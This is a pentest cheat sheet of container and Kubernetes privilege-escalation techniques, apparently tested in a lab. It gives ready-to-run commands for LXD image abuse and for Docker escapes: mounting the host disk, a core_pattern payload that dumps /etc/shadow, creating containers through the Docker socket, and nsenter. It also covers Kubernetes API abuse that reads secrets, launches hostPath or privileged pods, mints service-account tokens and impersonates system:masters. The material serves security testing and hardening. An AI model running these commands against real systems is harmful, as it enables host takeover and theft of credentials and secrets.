# Containers

### LXD Privilege Escalation

```bash
#Download on your Kali Machine
git clone https://github.com/saghul/lxd-alpine-builder.git
cd lxd-alpine-builder
./build-alpine

#Send the .tar.gz created on Kali to Linux Victim & use this commands
lxc image import ./yourfilename.tar.gz --alias myimage
lxc image list (this should show you your image got loaded)
lxc init myimage ignite -c security.privileged=true
lxc config device add ignite mydevice disk source=/ path=/mnt/root recursive=true
lxc start ignite
lxc exec ignite /bin/sh
```

{% embed url="https://github.com/saghul/lxd-alpine-builder.git" %}
LXD Alpine Linux image builder
{% endembed %}

## Docker Escapes

{% hint style="info" %}
Reproduced in a lab on Docker Engine 29.4.1 (Docker Desktop VM, kernel 6.12, cgroup v2, no AppArmor). Each escape was confirmed by reading a random flag file that existed only on the host. Hosts with AppArmor or SELinux enabled can block some of these, that was not tested.
{% endhint %}

### Enumeration from inside

```bash
#Am I in a container
ls /.dockerenv
cat /proc/1/cgroup

#Capabilities. Default container: 00000000a80425fb. Privileged: 000001ffffffffff
grep CapEff /proc/self/status

#Seccomp. 2 = filtered (default), 0 = disabled (privileged)
grep Seccomp /proc/self/status

#Docker socket mounted anywhere
find / -name "*.sock" -not -path "/proc/*" 2>/dev/null

#Host block devices visible (privileged)
grep -E 'vd|sd|nvme' /proc/partitions
```

### Privileged container: mount the host disk

```bash
mkdir /mnt/h
mount /dev/vda1 /mnt/h
ls /mnt/h
```

Mounting with `-o ro` failed (`already mounted`) because the device is already mounted read-write on the host. Mount it without options.

### Privileged container: core\_pattern (works on cgroup v2)

The classic `release_agent` escape needs cgroup v1. This one does not. The kernel runs the core dump handler as root in the host namespaces, and `/proc/%P/root` lets the host reach a file inside the container without knowing the overlay path.

```bash
#Payload inside the container. $1 is the host PID of the crashing process
cat > /payload << 'EOF'
#!/bin/sh
id > /proc/$1/root/out
cat /etc/shadow >> /proc/$1/root/out
EOF
chmod +x /payload

old=$(cat /proc/sys/kernel/core_pattern)
echo '|/proc/%P/root/payload %P' > /proc/sys/kernel/core_pattern
ulimit -c unlimited
sh -c 'kill -SEGV $$'
sleep 1
echo "$old" > /proc/sys/kernel/core_pattern   #Restore it: the setting is global to the host

cat /out
```

### CAP\_SYS\_ADMIN without --privileged

`/proc/sys` is read-only in the container, but with `CAP_SYS_ADMIN` a fresh procfs can be mounted and it is writable. Then use the same core\_pattern escape.

```bash
#docker run --cap-add SYS_ADMIN ...
echo x > /proc/sys/kernel/core_pattern     #Read-only file system
mkdir /p && mount -t proc proc /p
echo '|/proc/%P/root/payload %P' > /p/sys/kernel/core_pattern
```

### Docker socket with curl only

No docker client needed. Create a container that mounts the host root, start it and read its output.

```bash
S="--unix-socket /var/run/docker.sock"
curl -s $S http://localhost/version

#Use an image that already exists on the host: curl -s $S http://localhost/images/json
id=$(curl -s $S -H "Content-Type: application/json" \
  -d '{"Image":"ubuntu:24.04","Cmd":["cat","/host/etc/shadow"],"HostConfig":{"Binds":["/:/host"]}}' \
  http://localhost/containers/create | sed 's/.*"Id":"\([a-f0-9]*\)".*/\1/')
curl -s $S -X POST http://localhost/containers/$id/start
curl -s $S -X POST http://localhost/containers/$id/wait
curl -s $S "http://localhost/containers/$id/logs?stdout=1" --output -
curl -s $S -X DELETE http://localhost/containers/$id
```

The socket is `root:root 660`. As a non-root user inside the container the same commands returned nothing.

### Host PID namespace

```bash
#--pid=host with --privileged: full shell in the host namespaces
nsenter -t 1 -m -u -n -i sh

#--pid=host with CAP_SYS_PTRACE: host filesystem through /proc
ls /proc/1/root/
cat /proc/1/root/etc/shadow
```

`--pid=host` alone was **not** enough: host processes are visible in `ps`, but `/proc/1/root` and `/proc/1/environ` return `Permission denied`.

## Kubernetes

{% hint style="info" %}
Reproduced in a lab on a single-node k3s cluster (Kubernetes v1.34.1). Every command was run from inside a pod with only `curl` and the service account token of that pod. No `kubectl` needed.
{% endhint %}

### Setup inside any pod

```bash
ls /var/run/secrets/kubernetes.io/serviceaccount/     #ca.crt  namespace  token
T=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
A=https://kubernetes.default.svc
curl -sk -H "Authorization: Bearer $T" $A/version
```

### List your own permissions

Every account can ask the API what it is allowed to do in a namespace.

```bash
curl -sk -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -X POST \
  -d '{"kind":"SelfSubjectRulesReview","apiVersion":"authorization.k8s.io/v1","spec":{"namespace":"lab"}}' \
  $A/apis/authorization.k8s.io/v1/selfsubjectrulesreviews
#{"verbs":["list"],"apiGroups":[""],"resources":["secrets"]}
```

### "list secrets" is enough to read them

With only the `list` verb, reading a single secret is forbidden but the list response contains the data of all of them.

```bash
curl -sk -H "Authorization: Bearer $T" $A/api/v1/namespaces/lab/secrets
#"password": "U0VDUkVULURCLVBBU1NXT1JE"      -> base64 -d
```

### "create pods" to root on the node

```bash
#hostPath: read any file of the node
curl -sk -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -X POST \
  -d '{"apiVersion":"v1","kind":"Pod","metadata":{"name":"h"},"spec":{"restartPolicy":"Never","containers":[{"name":"c","image":"curlimages/curl","command":["cat","/host/etc/shadow"],"volumeMounts":[{"name":"h","mountPath":"/host"}]}],"volumes":[{"name":"h","hostPath":{"path":"/"}}]}}' \
  $A/api/v1/namespaces/lab/pods

#privileged + hostPID: run commands in the node namespaces
curl -sk -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -X POST \
  -d '{"apiVersion":"v1","kind":"Pod","metadata":{"name":"n"},"spec":{"restartPolicy":"Never","hostPID":true,"containers":[{"name":"c","image":"alpine","securityContext":{"privileged":true},"command":["nsenter","-t","1","-m","-u","-n","-i","sh","-c","id; hostname"]}]}}' \
  $A/api/v1/namespaces/lab/pods

#Read the output (needs get on pods/log)
curl -sk -H "Authorization: Bearer $T" $A/api/v1/namespaces/lab/pods/h/log
```

Both worked because the namespace had no Pod Security admission restrictions, which is the default.

### "create serviceaccounts/token" to become another account

Mint a token for a more privileged service account of the same namespace.

```bash
curl -sk -H "Authorization: Bearer $T" $A/api/v1/namespaces/lab/serviceaccounts     #Needs list, to find targets

NT=$(curl -sk -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -X POST \
  -d '{"apiVersion":"authentication.k8s.io/v1","kind":"TokenRequest","spec":{"expirationSeconds":3600}}' \
  $A/api/v1/namespaces/lab/serviceaccounts/sa-admin/token | grep -o '"token": "[^"]*"' | cut -d'"' -f4)

curl -sk -H "Authorization: Bearer $NT" $A/api/v1/namespaces/kube-system/secrets
```

### "impersonate" to cluster admin

```bash
curl -sk -H "Authorization: Bearer $T" -H 'Impersonate-User: anyone' -H 'Impersonate-Group: system:masters' \
  $A/api/v1/namespaces/kube-system/secrets
```

### Kubelet

On this cluster the kubelet API rejected anonymous requests (`https://<node>:10250/pods` returned 401) and the read-only port 10255 was closed.
